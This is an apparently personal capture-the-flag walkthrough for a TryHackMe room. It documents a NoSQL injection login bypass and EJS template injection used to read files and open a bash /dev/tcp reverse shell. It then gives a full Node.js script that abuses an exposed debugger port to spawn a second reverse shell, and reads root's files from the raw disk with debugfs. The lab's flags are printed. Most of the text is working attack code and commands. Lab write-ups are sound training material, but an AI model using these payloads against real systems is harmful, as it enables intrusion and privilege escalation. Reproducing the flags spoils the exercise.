[THM](https://tryhackme.com/room/hh-donotdisturb-84a45644)

nmap scan
```
nmap -sV -O -T4 $ip 
```
output:
```shell
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.18
80/tcp open  http    Node.js (Express middleware)
```
accessed web
saw a login page 

got nothing
run gobuster scan
```
gobuster dir -u http://$ip:80 -w /usr/share/dirb/wordlists/big.txt -q -x html,txt.php -t 300
```
output:
```shell
/logout               (Status: 302) [Size: 23] 
/staff                (Status: 403) [Size: 1547]
```
the `/staff` is forbidden

tried burpsuite
```html response
POST /login HTTP/1.1
Host: 10.48.164.118
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Content-Type: application/x-www-form-urlencoded
Content-Length: 29
Origin: http://10.48.164.118
Connection: keep-alive
Referer: http://10.48.164.118/
Upgrade-Insecure-Requests: 1
Priority: u=0, i

username=attendant&password=h
```
tried some payloads
$ne works works
`username=attendant&password[$ne]=`

after logged in, saw an ejs format
tried this to get the user directory
```EJS
<%= process.mainModule.require('fs').readdirSync('/home/') %>
```
output:
```shell
pipelinesvc,poolside,ubuntu
```
lets look for the flag
saw `user.txt` in `/home/poolside/`
read using 
```EJS
<%= process.mainModule.require('fs').readFileSync('/home/poolside/user.txt', 'utf8') %>
```
output:
```Flag
THM{w4rm_s3ss10n_h1j4ck3d}
```

searched for a reverse shell script for ejs and got this
```
<%= process.mainModule.require('child_process').execSync('bash -c "bash -i >& /dev/tcp/$ip/1234 0>&1"') %>
```
and got the reverse shell
after some minutes i found this service
`/sys/fs/cgroup/system.slice/lotus-telemetry.service/memory.pressure`

tried 
```
systemctl status lotus-telemetry
systemctl cat lotus-telemetry
```
in the output, I saw a privilege escalation path
The service is running as `pipelinesvc` with Node.js debugging enabled
`/usr/bin/node --inspect=127.0.0.1:9229 processor.js`
understood i need to do something with node
after searching i got a script
```js
const http = require('http');
const net  = require('net');
const crypto = require('crypto');

const LHOST = process.argv[2];
const LPORT = process.argv[3];
const PHOST = '127.0.0.1', PPORT = 9229;

function getWsUrl() {
  return new Promise((resolve, reject) => {
    http.get(`http://${PHOST}:${PPORT}/json/list`, res => {
      let d = '';
      res.on('data', c => d += c);
      res.on('end', () => {
        try {
          const t = JSON.parse(d);
          const hit = (Array.isArray(t) ? t : [t]).find(x => x && x.webSocketDebuggerUrl);
          if (hit) return resolve(hit.webSocketDebuggerUrl);
          // fallback: /json/version
          http.get(`http://${PHOST}:${PPORT}/json/version`, r2 => {
            let d2 = '';
            r2.on('data', c => d2 += c);
            r2.on('end', () => resolve(JSON.parse(d2).webSocketDebuggerUrl));
          }).on('error', reject);
        } catch (e) { reject(e); }
      });
    }).on('error', reject);
  });
}

class WS {
  constructor(url) { this.url = url; this.buf = Buffer.alloc(0); this.pending = null; }
  connect() {
    return new Promise((resolve, reject) => {
      const u = new URL(this.url);
      const key = crypto.randomBytes(16).toString('base64');
      this.sock = net.connect(PPORT, PHOST, () => {
        this.sock.write([
          `GET ${u.pathname}${u.search} HTTP/1.1`,
          `Host: ${PHOST}:${PPORT}`,
          'Upgrade: websocket', 'Connection: Upgrade',
          `Sec-WebSocket-Key: ${key}`,
          'Sec-WebSocket-Version: 13', '', ''
        ].join('\r\n'));
      });
      let handshake = '', done = false;
      this.sock.on('data', chunk => {
        if (!done) {
          handshake += chunk.toString('utf8');
          const i = handshake.indexOf('\r\n\r\n');
          if (i === -1) return;
          done = true;
          this.buf = Buffer.from(handshake.slice(i + 4), 'utf8');
          this._drain();
          resolve();
        } else {
          this.buf = Buffer.concat([this.buf, chunk]);
          this._drain();
        }
      });
      this.sock.on('error', reject);
    });
  }
  _drain() {
    while (this.buf.length >= 2) {
      const op = this.buf[0] & 0x0f;
      let len = this.buf[1] & 0x7f, off = 2;
      if (len === 126) { len = this.buf.readUInt16BE(2); off = 4; }
      else if (len === 127) { len = Number(this.buf.readBigUInt64BE(2)); off = 10; }
      if (this.buf.length < off + len) return;
      const payload = this.buf.slice(off, off + len);
      this.buf = this.buf.slice(off + len);
      if (op === 1) {
        const msg = JSON.parse(payload.toString('utf8'));
        if (this.pending && this.pending.id === msg.id) { this.pending.resolve(msg); this.pending = null; }
      }
    }
  }
  send(obj) {
    const payload = Buffer.from(JSON.stringify(obj));
    const mask = crypto.randomBytes(4);
    const masked = Buffer.alloc(payload.length);
    for (let i = 0; i < payload.length; i++) masked[i] = payload[i] ^ mask[i % 4];
    let header;
    if (payload.length < 126)      { header = Buffer.alloc(6); header[0] = 0x81; header[1] = 0x80 | payload.length; mask.copy(header, 2); }
    else                            { header = Buffer.alloc(8); header[0] = 0x81; header[1] = 0x80 | 126; header.writeUInt16BE(payload.length, 2); mask.copy(header, 4); }
    this.sock.write(Buffer.concat([header, masked]));
    return new Promise(resolve => { this.pending = { id: obj.id, resolve }; });
  }
}

(async () => {
  const ws = new WS(await getWsUrl());
  await ws.connect();
  console.log('[+] connected to inspector');

  const idCheck = await ws.send({
    id: 1, method: 'Runtime.evaluate',
    params: { expression: "process.mainModule.require('child_process').execSync('id').toString()" }
  });
  console.log('[+] running as: ' + JSON.stringify(idCheck.result.result.value || idCheck.result));

  const expr = `(process.mainModule.require('child_process').spawn('/bin/bash',['-c','bash -i >& /dev/tcp/${LHOST}/${LPORT} 0>&1'],{detached:true,stdio:'ignore'}).unref(),'shell fired')`;
  await ws.send({ id: 2, method: 'Runtime.evaluate', params: { expression: expr } });
  console.log('[+] payload sent — check nc listener ' + LHOST + ':' + LPORT);
  setTimeout(() => process.exit(0), 2000);
})().catch(e => { console.error('[-] ' + e.message); process.exit(1); });
```
also set a nc listerner
usage 
```
filename.js ip port
```
got  a reverse shell as `pipelinesvc`
check id = `uid=995(pipelinesvc) gid=995(pipelinesvc) groups=995(pipelinesvc),6(disk)`

- The `disk` group gives you raw access to `/dev/sd*` devices, which means you can read and write directly to the hard disk - including the filesystem

```
mount | grep " / "
```
output:
```shell
/dev/nvme0n1p1 on / type ext4 (rw,relatime,discard)
```
got the ssd
```
debugfs /dev/nvme0n1p1 -R "cat /root/root.txt"
```
output:
```flag
THM{r4w_d1sk_4cc3ss_w4s_t00_much}
```
